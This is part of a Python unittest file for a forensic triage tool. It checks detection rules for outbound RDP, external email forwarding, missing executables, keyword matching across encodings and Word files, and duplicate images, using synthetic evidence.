        """MS event 4648: TargetServerName / TargetInfo name the server the credentials were used for (TERMSRV/host for RDP)."""
        client = event_xml(1024, 1, 0, [("Name", "Server Name"), ("Value", "srv01.corp.example"), ("CustomLevel", "Info")], source=RDP_CLIENT)
        for server, info, flagged in (("localhost", "localhost", 0), ("srv01", "TERMSRV/srv01", 1), ("-", "TERMSRV/srv01.corp.example", 1)):
            used = event_xml(4648, 2, 30, [("TargetUserName", "kim"), ("TargetServerName", server), ("TargetInfo", info)])
            flags, _ = run_rows({"eventlog": collect_events([client, used])})
            self.assertEqual(len(flags.get("rdp.outbound", [])), flagged, server)

def mail_row(sender: str, to: str, *, mailbox: str = "mail/archive.mbox", **fields: object) -> dict[str, object]:
    return {"artifact_type": "email-message", "path": mailbox, "details": {"source_path": mailbox, "from": sender, "to": to, **fields}}


class MailboxOwnerTests(unittest.TestCase):
    def test_copy_in_another_folder_is_the_same_message(self) -> None:
        """RFC 5322 3.6.4: Message-ID identifies one message, however many folders hold it."""
        rows = [
            mail_row("kim@corp.example", "x@other.example", folder=folder, message_id=f"<{number}@corp.example>")
            for number in range(10)
            for folder in ("Sent Items", "Deleted Items")
        ]
        self.assertNotIn("email.external_forward_auto", run_rows({"email": rows})[0])
        rows += [mail_row("kim@corp.example", "x@other.example", folder="Sent Items", message_id=f"<{number}@corp.example>") for number in range(10, 20)]
        flags, _ = run_rows({"email": rows})
        self.assertEqual({flag["evidence"]["messages"] for flag in flags["email.external_forward_auto"]}, {20})

    def test_sender_of_a_newsletter_is_not_the_mailbox_owner(self) -> None:
        """RFC 5322 3.6.2: From names the author; a domain that never receives in this mailbox is not its owner's."""
        rows = [mail_row("news@shop.example", "kim@naver.com", mailbox="mail/received.eml")]
        rows += [mail_row("news@shop.example", "kim@corp.example, kim@naver.com", mailbox="mail/inbox.mbox") for _ in range(30)]
        rows += [mail_row("lee@corp.example", "kim@corp.example", mailbox="mail/inbox.mbox")]
        rows += [mail_row("kim@corp.example", "kim@naver.com", mailbox="mail/inbox.mbox")]
        flags, _ = run_rows({"email": rows})
        self.assertNotIn("email.external_forward_auto", flags)
        self.assertEqual([(flag["index"], flag["evidence"]["owner_domain"]) for flag in flags["email.bcc_self_or_personal"]], [(32, "corp.example")])

class FileListingTests(unittest.TestCase):
    def test_file_beyond_the_scan_limit_is_not_reported_missing(self) -> None:
        """files.json file_exclusions: files past the limit are counted, not listed; absence from the list proves nothing."""
        with tempfile.TemporaryDirectory() as temp:
            folder = Path(temp) / "evidence" / "Users" / "kim" / "Downloads"
            folder.mkdir(parents=True)
            for name in ("a.docx", "b.docx", "tool.exe"):
                (folder / name).write_bytes(b"x")
            trace = {"artifact_type": "bam-schema-entry", "path": "SYSTEM", "details": {"executable_path": r"C:\Users\kim\Downloads\tool.exe"}}
            for limit, inventory, known in ((1, True, False), (0, False, False), (0, True, True)):
                payload = run_files_scan(
                    folder.parents[2], categories=["documents"], limit=limit, inventory_all_files=inventory
                )
                flags, summary = run_rows({"windows-execution": [trace]}, files=payload)
                self.assertNotIn("execution.deleted_executable", flags, (limit, inventory))
                self.assertEqual(summary["file_listing_known"], known, (limit, inventory))

class FileRuleTests(unittest.TestCase):
    def matched(self, name: str, data: bytes, rule: dict[str, object], **scan: object) -> list[str]:
        with tempfile.TemporaryDirectory() as temp:
            evidence = Path(temp) / "evidence"
            evidence.mkdir()
            (evidence / name).write_bytes(data)
            rules = Path(temp) / "rules.json"
            rules.write_text(json.dumps([{"id": "r", **rule}]), encoding="utf-8")
            payload = run_files_scan(evidence, categories=["documents"], rule_set=load_rule_set(rules), **scan)
        return payload["candidates"][0].get("matched_rules", [])

    def test_keyword_is_found_in_text_files_of_every_encoding(self) -> None:
        """docs/rapidtriage-rule-engine.md: keyword = a part of the text; Notepad saves Korean text as UTF-16LE or CP949."""
        for codec in ("utf-8", "cp949", "utf-16", "utf-8-sig"):
            self.assertEqual(self.matched("memo.txt", "비밀번호는 다음과 같다".encode(codec), {"keyword": "비밀번호"}), ["r"], codec)

    def test_keyword_is_found_across_the_runs_of_a_word_document(self) -> None:
        """ECMA-376 17.3.2: a run is a formatting unit; Word splits one word over several, a paragraph ends the text."""
        w = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
        body = "<w:p><w:r><w:t>pass</w:t></w:r><w:r><w:t>word</w:t></w:r></w:p><w:p><w:r><w:t>end</w:t></w:r></w:p>"
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, "w") as archive:
            archive.writestr("word/document.xml", f'<w:document xmlns:w="{w}"><w:body>{body}</w:body></w:document>')
        self.assertEqual(self.matched("a.docx", buffer.getvalue(), {"keyword": "password"}), ["r"])
        self.assertEqual(self.matched("a.docx", buffer.getvalue(), {"keyword": "wordend"}), [])

class SimilarImageTests(unittest.TestCase):
    @staticmethod
    def image(folder: str, name: str, phash: int) -> dict[str, object]:
        return {
            "artifact_type": "media-image", "path": f"C:\\{folder}\\{name}.jpg",
            "details": {"perceptual_hash": f"{phash:016x}", "width": 1000, "height": 800},
        }

    def test_many_copies_of_one_picture_are_still_reported(self) -> None:
        """600 copies of one picture in two folders: more equal hashes than one comparison group (500) takes."""
        rows = [self.image("a" if index % 2 else "b", f"p{index}", 0x0123456789ABCDEF) for index in range(600)]
        flags, summary = run_rows({"media-image": rows})
        self.assertEqual(len(flags.get("media.phash_dup_cross_folder", [])), 600)
        self.assertEqual(summary["rule_limits"], {})

    def test_images_left_out_of_the_comparison_are_counted(self) -> None:
        """Different pictures sharing a hash band beyond the group size are not compared in that band: the summary says so."""
        rows = [self.image("a", f"p{index}", (index + 1) * 0x9E3779B97F4A7C15 % (1 << 57) << 7) for index in range(600)]
        _flags, summary = run_rows({"media-image": rows})
        self.assertEqual(summary["rule_limits"]["media.phash_dup_cross_folder"], {"rows_not_fully_compared": 600, "max_bucket": 500})
        self.assertEqual(limit_messages(summary), ["비교 대상이 많아 일부만 비교한 규칙: media.phash_dup_cross_folder 600행"])


if __name__ == "__main__":
    unittest.main()
